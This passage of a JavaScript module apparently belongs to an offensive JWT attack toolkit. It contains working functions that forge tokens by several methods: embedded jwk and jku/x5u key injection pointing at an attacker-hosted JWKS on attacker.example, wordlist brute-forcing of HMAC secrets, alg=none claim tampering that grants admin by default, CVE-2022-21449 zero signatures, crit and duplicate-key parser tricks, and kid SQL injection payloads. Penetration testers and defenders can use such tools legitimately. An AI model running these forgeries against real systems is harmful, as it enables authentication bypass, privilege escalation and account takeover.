}

async function exportPublicJwk(publicKey) {
  const jwk = await crypto.subtle.exportKey('jwk', publicKey);
  // Keep only the public members for embedding / JWKS hosting.
  delete jwk.d; delete jwk.p; delete jwk.q; delete jwk.dp; delete jwk.dq; delete jwk.qi;
  jwk.key_ops = ['verify'];
  jwk.ext = true;
  return jwk;
}

/**
 * jwt_attack_jwk_injection: generate a fresh RSA keypair, embed its public JWK in
 * the header (self-contained key, CVE-2018-0114 class) and sign RS256 with the
 * matching private key. Also emits a jku variant plus the JWKS the attacker would
 * host, so a server honoring header-supplied keys accepts the forgery.
 */
export async function jwtAttackJwkInjection(input, jkuUrl = '') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const kp = await crypto.subtle.generateKey(
    { name: 'RSASSA-PKCS1-v1_5', modulusLength: 2048, publicExponent: new Uint8Array([1, 0, 1]), hash: 'SHA-256' },
    true, ['sign', 'verify']);
  const jwk = await exportPublicJwk(kp.publicKey);
  const kid = 'attacker-key-1';
  jwk.kid = kid;

  const out = ['=== jwk / jku header injection (CVE-2018-0114 class) ==='];

  // Variant 1: embedded jwk
  {
    const h = { ...header, alg: 'RS256', kid, jwk };
    const signingInput = `${b64urlJson(h)}.${b64urlJson(payload)}`;
    const sig = await crypto.subtle.sign({ name: 'RSASSA-PKCS1-v1_5' }, kp.privateKey, stringToBytes(signingInput));
    out.push('[embedded jwk header] (self-signed, server trusts header key)');
    out.push(`${signingInput}.${toBase64Url(sig)}`);
    out.push('');
  }

  // Variant 2: jku pointing at attacker-hosted JWKS
  {
    const url = String(jkuUrl || '').trim() || 'https://attacker.example/.well-known/jwks.json';
    const h = { ...header, alg: 'RS256', kid, jku: url };
    const signingInput = `${b64urlJson(h)}.${b64urlJson(payload)}`;
    const sig = await crypto.subtle.sign({ name: 'RSASSA-PKCS1-v1_5' }, kp.privateKey, stringToBytes(signingInput));
    out.push(`[jku header -> ${url}]`);
    out.push(`${signingInput}.${toBase64Url(sig)}`);
    out.push('');
  }

  out.push('--- Host this JWKS at the jku URL ---');
  out.push(JSON.stringify({ keys: [jwk] }, null, 2));
  return out.join('\n').trimEnd();
}

/**
 * jwt_crack_secret / jwt_brute_hmac: brute-force the HMAC secret of an HS256/384/512
 * token against a newline-separated wordlist. Bounded. Returns the secret or a
 * clear "not found".
 */
export async function jwtCrackSecret(input, wordlist = '', wordlistName = 'custom', maxWords = 200000) {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';

  const parts = token.split('.');
  if (parts.length !== 3 || !parts[2]) return 'Error: token must have a signature (3 segments)';
  let header;
  try { ({ header } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const alg = normalizeAlg(header && header.alg);
  if (!HMAC_HASH[alg]) {
    return `Error: secret cracking only applies to HMAC tokens (HS256/384/512). Token alg: ${header.alg}`;
  }

  const signingInput = `${parts[0]}.${parts[1]}`;
  const expected = trimEndSet(parts[2], '=');

  // Shared wordlist source: a built-in list or a custom paste. resolveWordlist
  // keeps this identical to the other crack ops. When neither yields anything,
  // fall back to the bundled common-jwt-secrets list.
  const resolved = resolveWordlist(wordlistName, wordlist);
  let words = resolved.split(/\r?\n/).map(w => w.replace(/\r$/, '')).filter(w => w.length > 0);
  if (words.length === 0) words = getBuiltinWordlistText('common-jwt-secrets').split('\n');
  const bounded = words.slice(0, Math.max(1, Number(maxWords) || 200000));

  const hashName = HMAC_HASH[alg];
  const dataBytes = stringToBytes(signingInput);
  let tried = 0;
  for (const word of bounded) {
    tried++;
    try {
      const key = await crypto.subtle.importKey('raw', stringToBytes(word), { name: 'HMAC', hash: hashName }, false, ['sign']);
      const sig = toBase64Url(await crypto.subtle.sign('HMAC', key, dataBytes));
      if (sig === expected) {
        return `=== HMAC secret cracked ===\nAlgorithm: ${alg}\nSecret: ${word}\nTried: ${tried}/${bounded.length}`;
      }
    } catch {
      // skip a bad candidate, keep going
    }
  }
  const truncated = words.length > bounded.length ? ` (wordlist truncated to ${bounded.length} of ${words.length})` : '';
  return `=== HMAC secret NOT found ===\nAlgorithm: ${alg}\nTried: ${bounded.length} candidate(s)${truncated}`;
}

/**
 * jwt_tamper_claims: offensive claim-tampering helper. Merge attacker-controlled
 * claims (JSON) into the payload (e.g. {"admin":true}, {"exp":9999999999}) and
 * emit an alg=none unsigned token plus the modified payload. Useful quick win when
 * the target does not verify signatures.
 */
export function jwtTamperClaims(input, claims = '') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  let overrides = {};
  const c = String(claims || '').trim();
  if (c) {
    try { overrides = JSON.parse(c); }
    catch { return 'Error: claims must be valid JSON (e.g. {"admin":true})'; }
  } else {
    // Default high-value tampering: escalate + strip expiry.
    overrides = { admin: true, role: 'admin' };
  }

  const tampered = { ...payload, ...overrides };
  // Also remove expiry as a common bypass when requested implicitly.
  const stripped = { ...tampered };
  delete stripped.exp;
  delete stripped.nbf;

  const noneHeader = { ...header, alg: 'none' };
  const out = ['=== claim tampering helper ==='];
  out.push('Applied overrides: ' + JSON.stringify(overrides));
  out.push('');
  out.push('--- tampered payload ---');
  out.push(JSON.stringify(tampered, null, 2));
  out.push('');
  out.push('[alg=none, claims tampered]');
  out.push(`${b64urlJson(noneHeader)}.${b64urlJson(tampered)}.`);
  out.push('');
  out.push('[alg=none, claims tampered + exp/nbf removed]');
  out.push(`${b64urlJson(noneHeader)}.${b64urlJson(stripped)}.`);
  return out.join('\n');
}

// ---------------------------------------------------------------------------
// 2026 add-on attacks
// ---------------------------------------------------------------------------

/** Encode a raw JSON string (verbatim bytes) to base64url - needed for duplicate keys. */
function rawJsonB64url(rawJsonString) {
  return toBase64Url(stringToBytes(rawJsonString));
}

/**
 * jwt_attack_jku_x5u: point the jku (JWKS URL) and x5u (X.509 cert URL) headers at
 * an attacker-controlled URL. A fresh RSA keypair is generated and the token is
 * signed with its private key. A verifier that fetches keys from the header URL
 * without an allow-list will fetch the attacker key and accept the forgery.
 * Outputs both forged tokens plus the JWKS JSON to host at the jku URL.
 */
export async function jwtAttackJkuX5u(input, jkuUrl = '') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const kp = await crypto.subtle.generateKey(
    { name: 'RSASSA-PKCS1-v1_5', modulusLength: 2048, publicExponent: new Uint8Array([1, 0, 1]), hash: 'SHA-256' },
    true, ['sign', 'verify']);
  const jwk = await exportPublicJwk(kp.publicKey);
  const kid = 'attacker-key-1';
  jwk.kid = kid;

  const url = String(jkuUrl || '').trim() || 'https://attacker.example/.well-known/jwks.json';
  const x5uUrl = /jwks\.json$/.test(url) ? url.replace(/jwks\.json$/, 'cert.pem') : 'https://attacker.example/cert.pem';
  const spkiPem = derToPemLocal(await crypto.subtle.exportKey('spki', kp.publicKey), 'PUBLIC KEY');

  const out = ['=== jku / x5u header URL injection ==='];
  out.push('Technique: force the verifier to fetch the signing key from an attacker URL');
  out.push('placed in the header. Effective when the key source is not restricted to a');
  out.push('trusted allow-list. A fresh RSA keypair was generated; the token is self-signed.');
  out.push('');

  // jku variant
  {
    const h = { ...header, alg: 'RS256', kid, jku: url };
    const signingInput = `${b64urlJson(h)}.${b64urlJson(payload)}`;
    const sig = await crypto.subtle.sign({ name: 'RSASSA-PKCS1-v1_5' }, kp.privateKey, stringToBytes(signingInput));
    out.push(`[jku -> ${url}]`);
    out.push(`${signingInput}.${toBase64Url(sig)}`);
    out.push('');
  }

  // x5u variant
  {
    const h = { ...header, alg: 'RS256', kid, x5u: x5uUrl };
    const signingInput = `${b64urlJson(h)}.${b64urlJson(payload)}`;
    const sig = await crypto.subtle.sign({ name: 'RSASSA-PKCS1-v1_5' }, kp.privateKey, stringToBytes(signingInput));
    out.push(`[x5u -> ${x5uUrl}]`);
    out.push(`${signingInput}.${toBase64Url(sig)}`);
    out.push('');
  }

  out.push('--- Host this JWKS at the jku URL ---');
  out.push(JSON.stringify({ keys: [jwk] }, null, 2));
  out.push('');
  out.push('--- For x5u: host an X.509 (PEM) certificate wrapping this public key ---');
  out.push(spkiPem.trim());
  out.push('Note: x5u expects a PEM X.509 certificate chain. Wrap the key above in a');
  out.push('self-signed certificate (e.g. with openssl) and serve it at the x5u URL.');
  return out.join('\n').trimEnd();
}

// Local DER -> PEM (browser safe; no Node Buffer).
function derToPemLocal(der, label) {
  const b64 = btoa(bytesToBinary(new Uint8Array(der)));
  return `-----BEGIN ${label}-----\n${b64.match(/.{1,64}/g).join('\n')}\n-----END ${label}-----\n`;
}

const ECDSA_SIG_COORD = { ES256: 32, ES384: 48, ES512: 66 };

/**
 * jwt_attack_psychic_signature (CVE-2022-21449): for ECDSA-signed tokens, a
 * signature with r = s = 0 is mathematically invalid but was accepted by Java's
 * ECDSA verifier (Java 15-18) because it skipped the r,s != 0 check. Produces a
 * token with an all-zero signature of the correct length for the curve.
 */
export function jwtAttackPsychicSignature(input) {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const out = ['=== Psychic Signature (CVE-2022-21449) ==='];
  out.push('Condition: an ECDSA verifier that does not reject r=0 or s=0 (notably');
  out.push('Java/Nimbus on JDK 15-18). The all-zero signature is invalid per spec but');
  out.push('such verifiers accept it for ANY message, bypassing signature verification.');
  out.push('Only affects ES256/ES384/ES512 (ECDSA); has no effect on HMAC or RSA.');
  out.push('');

  const tokenAlg = normalizeAlg(header && header.alg);
  const algs = ECDSA_SIG_COORD[tokenAlg] ? [tokenAlg] : ['ES256', 'ES384', 'ES512'];
  if (!ECDSA_SIG_COORD[tokenAlg]) {
    out.push(`Token alg is "${header.alg}" (not ECDSA). Emitting a variant per ES curve - use the one the target expects.`);
    out.push('');
  }

  for (const alg of algs) {
    const coord = ECDSA_SIG_COORD[alg];
    const zeroSig = toBase64Url(new Uint8Array(coord * 2)); // r||s both zero
    const h = { ...header, alg };
    const forged = `${b64urlJson(h)}.${b64urlJson(payload)}.${zeroSig}`;
    out.push(`[${alg}] zero signature = ${coord * 2} bytes (r=${coord}B, s=${coord}B, both zero)`);
    out.push(forged);
    out.push('');
  }
  return out.join('\n').trimEnd();
}

/**
 * jwt_attack_crit: the "crit" header lists extension params the verifier MUST
 * understand or reject the token. Verifiers that ignore crit can be bypassed.
 * Emits tokens exercising: an unknown extension, a crit naming a param that is
 * absent, duplicate entries, an empty array, and a malformed (non-array) crit.
 * Tokens are HS256-signed (empty or provided secret) so a lenient verifier that
 * both ignores crit and mishandles the key will accept them.
 */
export function jwtAttackCrit(input, secret = '') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const sec = String(secret || '');
  const payloadB64 = b64urlJson(payload);
  const out = ['=== crit header abuse ==='];
  out.push('Technique: RFC 7515 says a verifier MUST reject a token whose "crit" lists an');
  out.push('extension it does not understand. Lenient verifiers ignore crit entirely.');
  out.push('Each token below is HS256-signed; pair with a weak/empty key for a full bypass.');
  out.push('');

  // Variants that CAN be produced with normal JSON (no duplicate keys).
  const variants = [
    { label: 'unknown single extension', hdr: { ...header, alg: 'HS256', crit: ['x-unknown-ext'], 'x-unknown-ext': 'ignored?' } },
    { label: 'crit names an absent param', hdr: { ...header, alg: 'HS256', crit: ['missing-param'] } },
    { label: 'empty crit array (invalid per spec)', hdr: { ...header, alg: 'HS256', crit: [] } },
    { label: 'crit lists a registered header (invalid per spec)', hdr: { ...header, alg: 'HS256', crit: ['alg'] } },
    { label: 'crit as a string, not array (malformed)', hdr: { ...header, alg: 'HS256', crit: 'x-unknown-ext' } },
  ];
  for (const { label, hdr } of variants) {
    const signingInput = `${b64urlJson(hdr)}.${payloadB64}`;
    const sig = hmacSignB64url('HS256', sec, signingInput);
    out.push(`[${label}]`);
    out.push(`${signingInput}.${sig}`);
    out.push('');
  }

  // Duplicate crit entries - needs a raw header (JSON.stringify would dedupe nothing,
  // but a duplicated array element is representable; we also duplicate the crit key).
  {
    const rawHeader = `{"alg":"HS256","typ":"JWT","crit":["dup","dup"],"crit":["other"]}`;
    const signingInput = `${rawJsonB64url(rawHeader)}.${payloadB64}`;
    const sig = hmacSignB64url('HS256', sec, signingInput);
    out.push('[duplicate crit key + duplicate array entry (raw JSON)]');
    out.push(`raw header: ${rawHeader}`);
    out.push(`${signingInput}.${sig}`);
  }
  return out.join('\n').trimEnd();
}

/**
 * jwt_attack_duplicate_keys: parser-differential forgery. The header and payload
 * JSON carry the same key twice with different values. Different JSON parsers keep
 * the first vs the last occurrence, so one component (e.g. the verifier) may read
 * alg=RS256 / admin=false while another (the app) reads alg=none / admin=true.
 * Built from raw JSON bytes because JSON.stringify cannot emit duplicate keys.
 */
export function jwtAttackDuplicateKeys(input, secret = '') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const sec = String(secret || '');
  const origAlg = (header && header.alg) || 'HS256';
  const out = ['=== duplicate-key parser differential ==='];
  out.push('Technique: duplicate JSON keys with conflicting values. Parsers disagree on');
  out.push('which wins (first vs last), so the verifier and the application can read');
  out.push('different claims from the same token. Built from raw JSON bytes.');
  out.push('');

  // Duplicate alg in header: first value = original (verifier may trust), second = none.
  {
    const rawHeader = `{"alg":"${origAlg}","alg":"none","typ":"JWT"}`;
    const rawPayload = JSON.stringify(payload);
    const forged = `${rawJsonB64url(rawHeader)}.${rawJsonB64url(rawPayload)}.`;
    out.push(`[duplicate "alg": "${origAlg}" then "none", empty signature]`);
    out.push(`raw header: ${rawHeader}`);
    out.push(forged);
    out.push('');
  }

  // Duplicate admin claim in payload: false then true. HS256-signed.
  {
    const base = { ...payload };
    delete base.admin;
    const inner = Object.entries(base).map(([k, v]) => `${JSON.stringify(k)}:${JSON.stringify(v)}`);
    const rawPayload = `{${['"admin":false', '"admin":true', ...inner].join(',')}}`;
    const rawHeader = `{"alg":"HS256","typ":"JWT"}`;
    const signingInput = `${rawJsonB64url(rawHeader)}.${rawJsonB64url(rawPayload)}`;
    const sig = hmacSignB64url('HS256', sec, signingInput);
    out.push('[duplicate "admin": false then true, HS256-signed]');
    out.push(`raw payload: ${rawPayload}`);
    out.push(`${signingInput}.${sig}`);
  }
  return out.join('\n').trimEnd();
}

/**
 * jwt_attack_kid_sql: kid header carrying a SQL injection that makes the key-lookup
 * query return an attacker-known value, so the token can be signed with that known
 * key and still verify. Signs HS256 with the known key via noble HMAC.
 * @param {string} knownKey  The value the injected query returns (default "attacker").
 */
export function jwtAttackKidSql(input, knownKey = 'attacker') {
  const token = String(input == null ? '' : input).trim();
  if (!token) return 'Error: no token provided';
  let header, payload;
  try { ({ header, payload } = decodeToObjects(token)); }
  catch (e) { return `Error: ${e.message}`; }

  const key = String(knownKey || 'attacker');
  const payloadB64 = b64urlJson(payload);
  // Each kid is crafted so the verifier's lookup query yields exactly `key`.
  const kids = [
    `nonexistent' UNION SELECT '${key}'-- -`,
    `nonexistent' UNION SELECT '${key}'#`,
    `' UNION SELECT '${key}`,
    `x' UNION SELECT '${key}' AS key-- -`,
  ];
  const out = ['=== kid SQL injection returning an attacker-known key ==='];
  out.push(`Technique: the kid is a UNION-based SQLi that forces the key-lookup query to`);
  out.push(`return "${key}". The token is then HS256-signed with that same key, so a`);
  out.push('verifier that resolves the key via the injectable query accepts it.');
  out.push('');
  for (const kid of kids) {
    const h = { ...header, alg: 'HS256', kid };
    const signingInput = `${b64urlJson(h)}.${payloadB64}`;
    const sig = hmacSignB64url('HS256', key, signingInput);
    out.push(`[kid: ${kid}]`);
    out.push(`${signingInput}.${sig}`);
    out.push('');
  }
  out.push(`Key used to sign all tokens above: ${key}`);
  return out.join('\n').trimEnd();
}
